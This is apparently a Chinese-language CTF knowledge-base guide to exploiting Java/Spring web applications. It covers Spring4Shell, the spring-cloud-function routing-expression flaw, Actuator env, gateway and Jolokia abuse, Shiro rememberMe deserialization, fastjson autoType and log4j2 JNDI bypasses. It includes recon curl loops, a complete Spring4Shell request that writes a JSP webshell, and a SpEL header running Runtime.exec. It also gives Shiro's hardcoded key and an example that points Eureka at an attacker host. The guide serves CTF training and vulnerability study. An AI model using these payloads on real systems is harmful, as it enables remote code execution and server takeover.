---
title: "CTF Web - Java/Spring 表达式、反序列化与利用链选型"
categories: ["web"]
topics:
  - "Spring4Shell 与 DataBinder 属性路径"
  - "SpEL 注入与 Spring Cloud 路由表达式"
  - "Actuator 写入口与配置劫持"
  - "Shiro rememberMe 与 fastjson autoType 门槛"
  - "ysoserial 链选择与 JDK 版本上限"
signals:
  - "Whitelabel Error Page"
  - "/actuator/env"
  - "class.module.classLoader"
  - "rememberMe=deleteMe"
  - "spring.cloud.function.routing-expression"
  - "autoType is not support"
  - "${jndi:ldap"
  - "aced0005"
load_when: "题目响应头出现 Apache-Coyote 或 Whitelabel Error Page、能访问 /actuator、Cookie 带 rememberMe、JSON 接口报 autoType、日志行里出现 ${jndi: 时加载：按版本与运行时在 SpEL、绑定、反序列化、JNDI 四条面之间选型，并判断哪条链真能落地。"
---
# CTF Web - Java/Spring 表达式、反序列化与利用链选型

> **适用版本**：Spring Framework 5.2–6.2、Spring Boot 2.0–3.4、spring-cloud-function 3.1/3.2、Spring Cloud Gateway 3.0/3.1、Apache Shiro 1.2.4–1.13、log4j2 2.0–2.17、fastjson 1.2.24–1.2.83、JDK 8u71–17（8u121/8u191 两个断点）
> **最后更新**：2026-12-14
> **覆盖**：Java Web 的四条可打面——参数绑定（Spring4Shell）、表达式（SpEL/EL/OGNL）、反序列化（rememberMe、autoType、原生序列化）、JNDI 落地（log4j2 与 Actuator 配置劫持）；给出版本×入口×链矩阵、前置条件、请求形态与失败特征
> **参考**：Spring Security Advisories、Oracle JDK 8u121/8u191 Release Notes、Apache log4j2 安全页、fastjson release notes、ysoserial 源码与 Shiro 安全公告
> **边界**：`knowledge/web-spring4shell.md`（`class.module.classLoader` 的逐段链路与落盘细节）、`knowledge/web-java-gadget-chains.md`（CC/CB/JDK7u21 的触发点拆解）、`knowledge/web-springboot-actuator-env-property-rce.md`（`/env` 写属性到四条落地链的全流程）、`knowledge/web-java-memory-shell.md`（拿到执行后的 Filter/Controller 内存马）

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

Java 题的题面信息密度比 PHP 高，但真正决定打法的变量只有四个：**框架**（Spring MVC / Boot / WebFlux / 非 Spring）、**运行时**（JDK 小版本 + 容器形态）、**入口**（绑定、表达式、序列化、日志、配置）、**可写面**（能否改配置、能否让目标出网）。前两个决定"能不能打"，后两个决定"打完能落什么地"。顺序不能颠倒：先定框架再谈 CVE，先定 JDK 再谈链，先测出网再谈 JNDI。

判定的核心是**版本窗口比漏洞名重要**。同一句 `class.module.classLoader` 在 Spring 5.3.17 上是 200/500 的业务报错，在 5.3.18 上是 400 `Invalid property`；同一个 `CommonsBeanutils1` 在 8u191 与 8u311 上都能跑，但换成依赖 `AnnotationInvocationHandler` 的 CC1 就全灭。把"现象→版本→可用手法"这条映射先建起来，比背 payload 有用得多。

| 首包现象 | 定性 | 一分钟验证 |
| --- | --- | --- |
| `Whitelabel Error Page` 或错误体 `{"timestamp":…,"status":500,"path":…}` | Spring Boot 2.x（3.x 默认错误体字段与 `Content-Type` 已变） | `curl -i /error` 看 `Content-Type` 与 JSON 字段名，别只看页面标题 |
| 响应头 `X-Application-Context` | Spring Boot 1.x（2.0 起移除该头），Actuator 在根路径 | 直接试 `/env` `/health` `/mappings`，不要试 `/actuator/env` |
| `Server: Apache-Coyote/1.1` 或错误页出现 `Apache Tomcat/9.0.x` | 外部 Tomcat + WAR | Spring4Shell 的 WAR 前提成立，继续确认 JDK 是否 ≥9 |
| `/actuator` 404 但 `/actuator/health` 200 | base-path 或暴露列表被改过（默认只暴露 `health`,`info`） | 扫 `/manage` `/api` `/internal` 前缀，并试独立管理端口 |
| `Set-Cookie: rememberMe=deleteMe` | Shiro 的 `CookieRememberMeManager` 生效 | 发一个随机 `rememberMe` 值，仍回 `deleteMe` 说明管理器在解密失败路径上 |
| 任一 JSON 接口回 `autoType is not support` | fastjson 1.2.25+，处于黑名单/关闭态 | 换一个必然命中的类名，看文案是否是 `safeMode not support autoType` |
| `?name=%23%7B7*7%7D` 回显 49 | SpEL 求值点 | 再发 `%24%7B7*7%7D`（`${}`），两者都回显说明是支持两种定界符的 EL 而非 SpEL |
| 上一次请求的 UA 出现在页面或管理端列表里 | 日志/消息被二次渲染，二阶注入候选 | 回显位发 `${7*7}` 与 `#{7*7}`，被求值即存在"日志→模板"通道 |

五分钟固定动作：

1. **冻结基线**：把首个带会话的请求原样存盘（header 全集、body 编码、URL 确切写法）。后面每一次"绕过"都只改其中一个变量。
2. **定栈**：错误页模板、响应头、Cookie 名（`JSESSIONID` 对 `rememberMe` 对 `SESSION`）、静态资源路径（`/webjars/` 是 Boot 特征）。能拿到 jar 就解包看 `BOOT-INF/lib`，比任何指纹都准。
3. **定运行时**：JDK 有四个决定链可用性的断点——8u71（CC1 的 `AnnotationInvocationHandler` 改写）、8u121（RMI `trustURLCodebase` 默认 false）、8u191（LDAP `trustURLCodebase` 默认 false）、JDK 17（模块强封装）。容器形态决定 Spring4Shell 能否落地：**外部 Tomcat + WAR** 才有 `AccessLogValve` 的 `pipeline`。
4. **枚举入口**：Actuator 全路径、任意吃表单的 POJO 端点、JSON 接口、Cookie、被记录进日志的字段、模板渲染点。每类入口单独记一行。
5. **记可写面**：`/env` 能否 POST、`/refresh` 是否存在、`/gateway/routes` 是否可写、`/jolokia` 是否允许 `exec`、有无上传。没有可写面时，反序列化与表达式是仅剩的两条路。

```bash
# 1) 栈与版本：错误页 + 头 + 静态资源
curl -s -i "http://T/does-not-exist-$$" | head -20
curl -s -o /dev/null -w '%{http_code} %{content_type}\n' "http://T/webjars/springfox-swagger-ui/x.js"

# 2) Actuator 面：先根路径后 /actuator，先 health 再逐个猜
for p in /health /actuator/health /actuator /env /actuator/env /actuator/info \
         /actuator/mappings /actuator/heapdump /actuator/jolokia /actuator/gateway/routes; do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code}' "http://T$p")"; echo "$p"
done

# 3) 绑定入口：找一个吃表单的 POST，用 class 前缀探是否被拦
curl -s -i -X POST "http://T/login" -d 'class.module.classLoader.x=1' | head -20

# 4) Shiro：发空 cookie 看是否回 deleteMe
curl -s -i -b 'rememberMe=AAAA' "http://T/" | grep -i 'set-cookie'

# 5) fastjson：错误文案就是版本指纹
curl -s -X POST "http://T/api/x" -H 'Content-Type: application/json' -d '{"@type":"aaa.bbb"}'
```

选型口径（三条互斥判断，先判第一条）：

- 有表单 POJO 绑定入口 + JDK 9+ + 外部 Tomcat WAR → 先打 **Spring4Shell**，它是唯一"无需出网、无需 classpath gadget"的写文件路径。
- 有可控 JSON 或 `rememberMe` Cookie + JDK 8 → 走**反序列化**：fastjson 看 autoType 三态，Shiro 看 key。
- 只有"用户输入进日志"且目标能出网 → 走 **log4j2/JNDI**；出网被禁时立刻放弃，转表达式面。

三条都不成立时，把力气花在**找可写面**（上传、模板、SQL 写文件、Actuator 改配置）而不是继续找 RCE 语法。

---

## 核心知识点

### 1. 版本 × 入口 × 链矩阵

读这张表的方法：先用"入口"列定位你能碰到的东西，再用"前置条件"列逐条验证（**必须同时满足**，缺一条就换行），最后用"失败特征"列判断是"这条路走不通"还是"参数不对"。矩阵只给选型，逐段链路在后续小节展开。

| 入口 / 漏洞 | 受影响版本 | 前置条件（需同时满足） | 请求形态 | 首选链 / 落地 | 失败特征 |
| --- | --- | --- | --- | --- | --- |
| Spring4Shell `CVE-2022-22965` | Spring Framework `<5.3.18`、`<5.2.20`（5.2.19 及更早） | Spring MVC + JDK 9+ + 外部 Tomcat 的 WAR 部署 + 存在 POJO 表单绑定端点 | `POST` + `application/x-www-form-urlencoded`，参数名以 `class.module.classLoader.` 开头 | 改 `AccessLogValve` 的 `pattern`/`suffix`/`prefix` 写 JSP | 400 `Invalid property 'class'`（已修或被 `disallowedFields` 拦）；500 且栈里 `getModule()` 为 null（JDK 8）；写入成功但访问 404（非 WAR、无 `AccessLogValve`、`directory` 不对） |
| `CVE-2022-22963` | spring-cloud-function `3.1.0–3.1.5`、`3.2.0–3.2.2` | 引入 spring-cloud-function 且启用 routing function（默认有 `/functionRouter` 端点） | `POST /functionRouter`，header `spring.cloud.function.routing-expression`，`Content-Type: text/plain`，body 任意非空 | SpEL 直接执行（`T(java.lang.Runtime)` 或 `ProcessBuilder`），输出经函数返回值回显 | 404（无 `functionRouter`）；500 含 `SpelEvaluationException`/`EL1007E`（表达式语法或类被拒）；3.1.6+/3.2.3+ 上表达式被判定为不安全而拒绝 |
| Actuator `/env` + `/refresh` | Boot 2.0–2.5 可 POST；2.6 起 `management.endpoint.env.post.enabled` 默认 false | `management.endpoints.web.exposure.include` 含 `env`（Boot 2.x 默认只暴露 `health`,`info`）；`spring-cloud-context` 提供 `/refresh` | `POST /actuator/env` JSON `{"name","value"}`，随后 `POST /actuator/refresh` | `logging.config` 指向恶意 logback 配置；`eureka.client.serviceUrl.defaultZone` 触发 XStream；数据源属性换 JDBC URL | 405/404（未暴露，或 2.6+ 关了写）；`/refresh` 404（无 spring-cloud-context）；refresh 200 但值未变（该键不在 rebind 范围） |
| Actuator `/gateway/routes` `CVE-2022-22947` | Spring Cloud Gateway `3.1.0`、`3.0.0–3.0.6` | 引入 gateway 且暴露 `gateway` 端点（`management.endpoint.gateway.enabled=true` 且 exposure 含之） | `POST /actuator/gateway/routes/{id}`，`filters[].args.value` 里塞 `#{…}`；再 `POST /actuator/gateway/refresh` | SpEL 求值，结果由 `AddResponseHeader` 之类的 filter 回显 | 404（无 gateway 或未暴露）；400 带 SpEL 报错（表达式语法错）；3.1.1+/3.0.7+ 拒绝 |
| Actuator `/jolokia` | 引入 `jolokia-core` 且暴露 `jolokia` | 同上；Jolokia 未置只读（`allowExec`） | `GET/POST /actuator/jolokia/exec/<mbean>/<op>/<args>` | logback `reloadByURL`、Tomcat `createStandardContext`、`MLet` | 403（`allowExec=false` 或代理只读）；404（未暴露/无 jolokia）；500 带 `InstanceNotFoundException` |
| Shiro `rememberMe` `CVE-2016-4437` | Shiro `≤1.2.4` 内置硬编码 key；更高版本只要 key 没换同样中招 | `CookieRememberMeManager` 默认开启（`securityManager.rememberMeManager` 存在） | `Cookie: rememberMe=<base64(IV‖AES-CBC(Java 序列化流))>` | `CommonsBeanutils1`（优先）/ `CommonsCollections6` / `JRMPClient` | 响应 `Set-Cookie: rememberMe=deleteMe`（解密或反序列化失败）；500 且栈里有 `ObjectInputStream`（key 对但链不对） |
| log4j2 `CVE-2021-44228` | `2.0-beta9–2.14.1`；2.15.0 仍有 `CVE-2021-45046`；2.16.0 关 lookup；2.17.0 修递归 | 用户可控字符串进入日志 message，且 lookup 未关（2.16 前默认开） | 任意被记录的字段：UA、`X-Api-Version`、参数、用户名 | JNDI 拉远程 class（老 JDK）→ 本地 `ObjectFactory` → LDAP `javaSerializedData` | 2.16+ 完全无回连；8u191+ 只有 LDAP 连接、无 HTTP 取 class；WAF 拦 `${` |
| fastjson autoType | `1.2.24` 及以前全开；`1.2.25–1.2.79` 黑名单与绕过；`1.2.80+` 需新 gadget；`1.2.83` 修 `CVE-2022-25845` | 业务用 `JSON.parse/parseObject` 解析可控输入 | `{"@type":"…"}` 或数组式类型包装 `[类名,{…}]` | `JdbcRowSetImpl`→JNDI；`TemplatesImpl`（需 `SupportNonPublicField`）；第三方 gadget | `autoType is not support. xxx`（黑名单/关闭态）；`safeMode not support autoType`（1.2.68+ 开了 safeMode）；`@type` 被当普通字段（不是 fastjson 或已升 2.x） |
| Jackson 多态 | jackson-databind 2.x 且开了 `enableDefaultTyping`/`activateDefaultTyping`/`@JsonTypeInfo` | 多态类型信息来自输入 | `["com.sun.rowset.JdbcRowSetImpl",{"dataSourceName":"ldap://…"}]` 或 `@class` 字段 | setter 型 gadget（JNDI 首选，`_bytecodes` 写不进去） | 400 `Unexpected token` / 类被 `SubTypeValidator` 黑名单拒 |
| XStream（经 Actuator 属性） | xstream `≤1.4.x`（1.4.18+ 默认白名单） | 能写 `eureka.client.serviceUrl.defaultZone` 并触发出站 | 属性写入 + 一次真实的注册中心请求 | XStream 反序列化 → 直接执行 | 无出站（内网隔离）；xstream 新版本默认白名单直接拒 |

读表的三条规则：

- **版本优先于名称**：`CVE-2021-44228` 这个名字人人都知道，但 2.16.0 之后它在 message 面上已经没有求值点，"名字对、版本不对"是最常见的假阳性。
- **前置条件是合取**：Spring4Shell 的四个条件缺任何一个都打不通，尤其是"外部 Tomcat WAR"这一条——Spring Boot 可执行 jar 里没有可改写的 `AccessLogValve` 的 `pipeline` 结构，payload 会返回 200 但什么也不发生。
- **失败特征要能证伪**：看到 400 `Invalid property` 就该停手换面，不要靠换编码再试二十次；看到 `deleteMe` 还在回，就不要浪费时间换 gadget，先解决 key。

### 2. Spring4Shell 与 CVE-2022-22963：绑定路径与路由表达式

两个 2022 年的 Spring 官方漏洞经常被混为一谈，实际入口完全不同：一个是**参数名**被当成属性路径去解析，一个是**HTTP header 的值**被当成 SpEL 求值。共同点是"用户输入进了不该进解释器"。

**Spring4Shell（CVE-2022-22965）** 的根因是 `WebDataBinder` + `BeanWrapperImpl` 把 `class` 当成普通属性名。Spring MVC 接表单时按 `a.b.c` 逐段走 `PropertyDescriptor`，于是 `class` 拿到目标 POJO 的 `Class`，再往后是 JDK 9+ 才有的 `module`，最后落到 `classLoader` → Tomcat 的 `resources.context.parent.pipeline.first`，也就是 `AccessLogValve`。这条链是 2010 年 `CVE-2010-1622`（`class.classLoader`）的翻版：当年只过滤了 `class.classLoader` 这个具体前缀，没有解决"属性路径能触达 `class`"本身。

四个必须同时满足的条件：

1. **Spring MVC**（`spring-webmvc` 在 classpath，`DispatcherServlet` 在处理请求），且控制器参数是普通 POJO/`@ModelAttribute`，不是 `@RequestBody` 的 DTO（JSON body 走消息转换器，不经过 `WebDataBinder`）。
2. **JDK 9+**：`class.module` 依赖 `java.lang.Module#getModule()`。JDK 8 上这一跳是 null，链路直接断在 `module`。
3. **外部 Tomcat 且 WAR 部署**：`AccessLogValve` 的 `pipeline` 结构只在容器里有；Spring Boot 内嵌 Tomcat 的可执行 jar 没有可用的 `pipeline.first`，公开 payload 会静默失效（可转其它属性面，见变体）。
4. **`spring-webmvc` < 5.3.18 且 < 5.2.20**，或项目没有自定义 `@InitBinder` 设置 `setDisallowedFields("class.*")`。

请求形态是**表单编码**，参数名本身就是路径。要点是：`pattern` 的值必须 URL 编码后发送，JSP 代码通过 `%{c2}i` 从自定义请求头走私进日志行，再用 `suffix=.jsp`、`prefix=shell`、`fileDateFormat=`（置空）把日志文件变成可访问的 `shell.jsp`。

```http
POST /login HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20...&
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&
class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&
class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell&
class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat=
```

随后带 `c2: <JSP 代码>` 的任意请求会让日志里出现该代码，再访问 `/shell.jsp` 即落地。逐段链路（`resources` → `StandardRoot` → `StandardContext` → `Host` → `StandardPipeline` → `first`）与写入后的路径推算见 [web-spring4shell.md](knowledge/web-spring4shell.md)。

失败分支要能分辨：

- **400 `Invalid property 'class'`**：5.3.18+ 的默认 `disallowedFields`，或被自定义 `@InitBinder` 拦。此时可试大小写变体（`Class.module.…`）——5.3.18/5.2.20 的初版修复用的大小写敏感匹配，随后 `CVE-2022-22968` 才补齐，具体版本行为以官方公告为准。
- **500 且栈里 `getModule()` 返回 null**：JDK 8，换面。
- **200/500 但没有文件**：不是 WAR、`directory` 写错、Tomcat 进程对目标目录无写权限，或 `AccessLogValve` 未启用（`conf/server.xml` 里被注释掉）。判据是 `logs/localhost_access_log.*` 是否在增长。
- **JSON body 打不通**：`@RequestBody` 不经 `WebDataBinder`，必须找吃表单的端点（登录、搜索、注册、`@ModelAttribute` 的查询对象）。
- **WAF 直接 403**：`class.module` 是强特征，可试参数名分片与编码，但成功率低，优先换面。

**CVE-2022-22963** 在 Spring Cloud Function。routing function 允许调用方用 `spring.cloud.function.routing-expression` 这个 header 指定"这次请求该路由到哪个函数"，该表达式的求值器是 `SpelExpressionParser`，没有任何沙箱。

```http
POST /functionRouter HTTP/1.1
Host: target
Content-Type: text/plain
spring.cloud.function.routing-expression: T(java.lang.Runtime).getRuntime().exec(new String[]{"sh","-c","id"})

x
```

条件与判据：

- 端点默认是 `POST /functionRouter`；若应用把 `spring.cloud.function.definition` 设成具体函数名，这个路由端点就不存在，返回 404。
- body 必须非空，且 `Content-Type` 为 `text/plain`（部分版本对 JSON 走另一套解析，header 不参与求值）。
- 成功时响应体是函数返回值；命令无回显时用 `T(org.springframework.util.StreamUtils).copy(...)` 把输出塞进返回值，或直接反连/写文件。
- 失败：500 带 `SpelEvaluationException`/`EL1007E` 说明表达式被解析了但执行失败（类名写错、被 `SimpleEvaluationContext` 限制）；404 说明端点不存在；3.1.6/3.2.3 之后同类表达式被显式判定为不安全而拒绝。

两者的判定分界很干脆：**能改参数名并看到绑定报错 → Spring4Shell；能改 header 并看到 SpEL 报错 → 路由表达式**。都不成立时，下一站是 Actuator 的可写端点，而不是继续在参数上做变形。

### 3. Actuator 与 Spring Cloud：写入口与 SpEL 面

Actuator 的价值不在于"能读配置"，而在于**它是少数能把攻击者数据写进 `Environment` 的入口**。一旦能写属性，问题就从"找 RCE 语法"变成"找哪个 `@ConfigurationProperties` 会被重新绑定"。

先分清暴露模型，否则会一直在 404 上打转：

- Boot 1.x：端点在**根路径**（`/env`、`/health`、`/mappings`），由 `endpoints.<name>.enabled` 控制，默认开启大半，但 `management.security.enabled=true` 时要求认证。
- Boot 2.0+：默认前缀 `/actuator`（`management.endpoints.web.base-path` 可改），默认**只暴露 `health` 和 `info`**。看到 `/actuator/env` 返回 200，说明运维显式放开过 exposure，这本身就是"配置被改过"的信号。
- 独立管理端口：`management.server.port` + `management.server.base-path`，常在 8081/9090 上，主站扫不到。`/actuator` 全 404 时先扫相邻端口。

| 端点 | 需要的开关 | 能做什么 | 典型落地 |
| --- | --- | --- | --- |
| `/actuator/env` | exposure 含 `env`；写还需 Boot ≤2.5 或 `management.endpoint.env.post.enabled=true` | 读全部 PropertySource（常含明文密码）；POST 写属性 | 见下方四条落地链 |
| `/actuator/refresh` | exposure 含 `refresh`；classpath 有 `spring-cloud-context` | 触发 `ContextRefresher`，重建 `@ConfigurationProperties` | 让上一步写入的值生效 |
| `/actuator/gateway/routes` | exposure 含 `gateway`；引入 Spring Cloud Gateway | 增删路由，`filters[].args` 里的 `#{…}` 会被 SpEL 求值 | 一步写、二步 `refresh`、三步读回显 |
| `/actuator/jolokia` | exposure 含 `jolokia`；`jolokia-core` | 任意 MBean 操作（`exec`/`set`/`read`） | logback `reloadByURL`；Tomcat `createStandardContext` |
| `/actuator/heapdump` | exposure 含 `heapdump` | 下载堆转储 | 离线抓密码、key、`flag` |
| `/actuator/loggers` | exposure 含 `loggers` | 改包级日志级别 | 把 `org.springframework` 调到 `TRACE` 看内部参数与 SQL |
| `/actuator/mappings`、`/beans`、`/configprops`、`/conditions` | 同上 | 全量路由表、Bean 图、配置结构 | 建面：找没在前端出现的 Controller 与过滤器链 |
| `/actuator/shutdown` | 默认 `false` | 优雅停机 | 极少用；重启类利用的前置 |
| `/actuator/threaddump`、`/actuator/metrics`、`/actuator/prometheus` | 同上 | 线程栈、指标 | 侧信道：命令执行时的线程名与耗时 |

`/env` 写的报文语义是"向名为 `applicationConfig: [classpath:/application.yml]` 之类的 PropertySource 追加一个键"，不是替换。所以：

- 单值键：`{"name":"eureka.client.serviceUrl.defaultZone","value":"http://attacker/eureka/"}`。
- 需要整体覆盖的结构（如 `spring.datasource`）要先删/改多个键，或改用 `{"name":"spring.datasource.hikari.jdbc-url","value":"…"}` 这种叶子键。
- 写入只影响 `Environment` 的**下一次绑定**：`@ConfigurationProperties` 需要 `/refresh` 才会重建；`@Value` 注入的字段不会变；`server.*` 这类只在启动期读的键改了也没用。

四条落地链的代价排序（从轻到重），细节与报文见 [web-springboot-actuator-env-property-rce.md](knowledge/web-springboot-actuator-env-property-rce.md)：

1. **数据源属性 → JDBC URL**：`spring.datasource.driver-class-name` + `spring.datasource.url`，换成 H2 的 `INIT=RUNSCRIPT FROM 'http://…'`、MySQL 的 `autoDeserialize=true` + `detectCustomCollations`、或 Derby 的 `create=true`。只依赖 classpath 上有没有对应驱动，最轻。
2. **`eureka.client.serviceUrl.defaultZone` → XStream**：把注册中心指向攻击者，客户端用 XStream 解析响应；能否执行取决于 xstream 版本（1.4.18+ 默认白名单）。
3. **`logging.config` → 恶意 logback/log4j2 配置**：指向攻击者托管的 XML，配置里的 appender 用 JDBC 驱动或自定义类落地。多数版本 `LoggingSystem` 只在启动时读该键，`/refresh` 不一定重载——需要重启窗口，或改 `spring.cloud.bootstrap.location` 一类会被真正重新加载的键。
4. **`spring.main.sources` → 追加配置类**：只在 `SpringApplication.run` 阶段读取，`refresh` 无效，必须重启。CTF 里除非有重启/热部署（`spring-boot-devtools`）否则不用。

Gateway 的 SpEL 是另一条线（`CVE-2022-22947`，3.1.0 与 3.0.0–3.0.6）：
写入时 `filters` 里的 `args.value` 会经过 `ShortcutConfigurable` 的 SpEL 求值，所以 `#{T(java.lang.Runtime)…}` 直接执行；路由定义本身只写不读回显，要让结果可观测，用 `AddResponseHeader` 这类把求值结果放进响应头，或让 SpEL 写文件/反连。顺序是"写路由 → `POST /actuator/gateway/refresh` → 访问该路由 → 删除路由"，第三步不做会留下痕迹。失败特征：404 说明 `gateway` 端点没暴露或网关不在 classpath；400 带 SpEL 语法错说明表达式写坏了；3.1.1/3.0.7 之后同类表达式被拒。

Jolokia 的用法是把 MBean 操作变成 HTTP：`/actuator/jolokia/exec/<domain>:<k=v>/<operation>/<arg1>/<arg2>`。两条常用链——logback 的 `reloadByURL`（需要 logback 注册了 JMXConfigurator，且目标能取到攻击者的 XML）、Tomcat 的 `createStandardContext`（需要 `Catalina:type=Host` 之类 MBean 可写，且 Tomcat 的 `StandardContext` 属性可设）。失败特征：403 是 Jolokia 的 `allowExec=false` 或代理只读模式；500 `InstanceNotFoundException` 说明 MBean 名写错。JMX 侧的完整利用面见 [web-java-rmi-jmx-attack.md](knowledge/web-java-rmi-jmx-attack.md)。

### 4. Shiro rememberMe：key、CBC/GCM 与链选择

Shiro 的三步管线是固定的：`Cookie` → Base64 解码 → 解密 → `ObjectInputStream.readObject`。第三步没有任何类过滤，所以只要前两步可控，就等价于一个公开的反序列化入口。

```
rememberMe = base64( IV(16B) || AES-CBC(PKCS5Padding, cipherKey, java序列化字节) )
```

关键细节：

- 默认实现是 `AesCipherService`，即 **AES/CBC/PKCS5Padding**，128 位 key，IV 每次随机生成并**前置**在密文里。所以 Base64 解出来的前 16 字节是 IV，剩下的才是密文，长度必须是 16 的倍数。
- `AbstractRememberMeManager` 里有一份硬编码默认 key（`Base64.decode("kPH+bIxk5D2deZiIxcaaaA==")`）。1.2.4 及以前直接用它；之后的版本要求显式配置，但教程与脚手架把它抄得到处都是，所以"版本很新"不代表"key 换过"。
- 登录成功后服务端下发 `rememberMe` 是按 `username + 过期时间` 生成的合法票据；拿到它就能直接观察密文长度与结构，比盲爆更快。

判活与判 key 的三段递进：

1. **判活**：随便发 `rememberMe=AAAA`，若响应里出现 `Set-Cookie: rememberMe=deleteMe`，说明 `CookieRememberMeManager` 在跑（解密失败会主动下发删除指令）。
2. **判 key**：用候选 key 加密一段**无害**的 `SimplePrincipalCollection`（随机用户名），发送后若**不再**回 `deleteMe`、且行为变成"已登录"（302 到首页、返回用户名），key 即命中。这一步不落地 gadget，风险最低，应该永远先做。
3. **判链**：key 命中后再换 gadget。此时代理解密成功但反序列化失败会返回 500，栈里出现 `ObjectInputStream`/`InvalidClassException`/`ClassNotFoundException`——这三个异常分别对应"链结构错""版本不兼容""依赖缺失"。

CBC 与 GCM 的差异决定了能不能"无 key 打"：

| 维度 | AES-CBC（默认） | AES-GCM（应用显式换成 GCM 的少数部署） |
| --- | --- | --- |
| 密文布局 | `IV(16) ‖ ciphertext`，PKCS#5 填充 | `IV(12) ‖ ciphertext ‖ tag(16)`，AEAD |
| 完整性 | 无，可篡改 | 有 tag，篡改即失败 |
| 无 key 攻击 | `CVE-2019-12422`（Shiro-721）填充预言：靠"填充错"与"反序列化错"的响应差异逐字节恢复明文，再伪造 | 填充预言失效；只剩 key 爆破 |
| 认证失败表现 | 解密失败 → `deleteMe`；解出但反序列化失败 → 500 | tag 校验失败 → 一律 `deleteMe`，无差异化 |
| 判定方法 | 长度 %16==0 且前 16 字节等于 IV | 长度 %16==12（或 28 起），tag 在尾部；`AesCipherService` 的 mode 由应用设置 |

GCM 还有一个理论面：若应用自己管 IV 并**复用**，GCM 的认证密钥可被恢复进而伪造任意密文（"forbidden attack"）。CTF 里极少见，判据是同一账号多次登录下发的 `rememberMe` 前 12 字节是否重复。

链选择按 JDK 与 classpath 走：

- **首选 `CommonsBeanutils1`**：Shiro 应用（尤其 1.2.x–1.4.x）classpath 上普遍有 `commons-beanutils`；而且 ysoserial 的 CB1 用 `String.CASE_INSENSITIVE_ORDER` 当 `BeanComparator` 的比较器，**不依赖 `commons-collections` 的 `ComparableComparator`**，可移植性最好。
- **次选 `CommonsCollections6`**：目标有 `commons-collections` 3.1–3.2.1 时最稳，不依赖 `AnnotationInvocationHandler` 的旧语义，JDK 8 全系可用。
- **有 cc4 无 cc3**：`CommonsCollections2`。
- **JDK 17 / 强封装**：`JRMPClient` + 本地 `JRMPListener` 二次下发，或干脆放弃 Shiro 换别的入口。
- **只做探测**：`URLDNS`，只发 DNS 不执行，用来确认"解密成功且真的进了 `readObject`"。

失败特征的对应关系要背下来：`deleteMe` 一直回 → key 错或不是 Shiro；500 且栈含 `ObjectInputStream` → key 对、链错；500 且 `ClassNotFoundException: org.apache.commons.collections.…` → 依赖缺失，换 CB1 或 CC 的另一版本；连接被重置/响应超时 → gadget 真的执行了（命令阻塞了响应线程），这时去收 DNS/反连。

Shiro 是无回显的，回显方案只有三种：DNS/HTTP 反连确认、命令结果写进 web 可访问目录、把结果拼进异常信息再触发 500 页面。持久化与内存马见 [web-java-memory-shell.md](knowledge/web-java-memory-shell.md)；Cookie 字节结构与 padding oracle 的完整推导见 [web-shiro-deserialization.md](knowledge/web-shiro-deserialization.md)。

### 5. log4j2：lookup 关闭后的替代面

Log4Shell 的原始形态（`${jndi:ldap://…}` 进 message）在 2.16.0 之后已经死了两次：一次是**消息里的 lookup 默认不再求值**，一次是 **JNDI lookup 默认禁用**（`log4j2.enableJndiLookup=false`）。所以在新版本上"继续发 `${jndi:…}`"不是攻击，是自欺。

版本与断点：

| 版本 | 状态 | 说明 |
| --- | --- | --- |
| 2.0-beta9 – 2.14.1 | 全开 | message lookup + JNDI，`CVE-2021-44228` |
| 2.15.0 | 部分 | 限制了部分 lookup，仍有 `CVE-2021-45046`（特定 pattern 下可绕过） |
| 2.16.0 | 关 message lookup、关 JNDI | 两处默认值同时收紧 |
| 2.17.0 | 修递归 lookup DoS | `CVE-2021-45105` |
| 2.17.1 | 修 JDBC appender | `CVE-2021-44832`，需要能改配置 |
| 2.17.2+ | 默认安全 | 只剩配置注入与本地命名空间两条面 |

lookup 被关之后，仍有三条能走的路，共同点是**绕过"远程类加载"这一环**：

**① 本地 JNDI factory（最通用）**。JNDI 的限制只针对"从 codebase 拉 class"。如果 LDAP 返回的是一个 `Reference`，其 `factory` 指向**目标 classpath 上已有的类**，就不再受 `trustURLCodebase` 约束。Tomcat 自带 `org.apache.naming.factory.BeanFactory`，它的 `forceString` 属性可以把任意 setter 名映射到任意单参方法：只要构造一个 `javax.el.ELProcessor` 实例，再让 `forceString=x=eval`，`x` 的值就会被 `ELProcessor.eval()` 执行。这条路在 JDK 8u191+/11/17 上都成立，是当前最稳的一跳。

**② LDAP 返回序列化对象**。LDAP entry 可以带 `javaSerializedData` 属性，客户端会把它反序列化成对象——这是**目标端的 `readObject`**，与 codebase 无关，因此不受 `trustURLCodebase` 影响。前提是目标 classpath 上有可用链（CC/CB 等）。注意后续 JDK 增加了 `com.sun.jndi.ldap.object.trustSerialData` 开关来关闭这条路径，默认值与生效版本以 Oracle release notes 为准。

**③ 本地命名空间 `java:comp/env`**。`${jndi:java:comp/env/xxx}` 解析的是应用私有命名空间里的资源，不出 JVM，因此完全不涉及 codebase 校验。它本身不能凭空造对象，但和"能写配置/能写 `/env`"配合时是干净的落地跳板：先用 Actuator 或配置注入塞一个 `Resource` 定义，再用 lookup 触发它的 factory。

其余可用的非 JNDI lookup（信息面，不是 RCE）：

- `${env:…}`、`${sys:…}`、`${java:…}`：读环境变量、系统属性、JVM 版本。CTF 里常用来直接读 `FLAG` 环境变量，别忽视。
- `${docker:…}`、`${k8s:…}`：容器/集群元信息。
- `${script:…}`：JDK 8 的 Nashorn 还在时可直接执行脚本；JDK 15 起 Nashorn 被移除，这条路对 17 无效。
- `${date:…}`、`${lower:…}`、`${::-X}`：格式化与嵌套，主要用于 WAF 绕过，2.15 之后嵌套 lookup 也被限制。

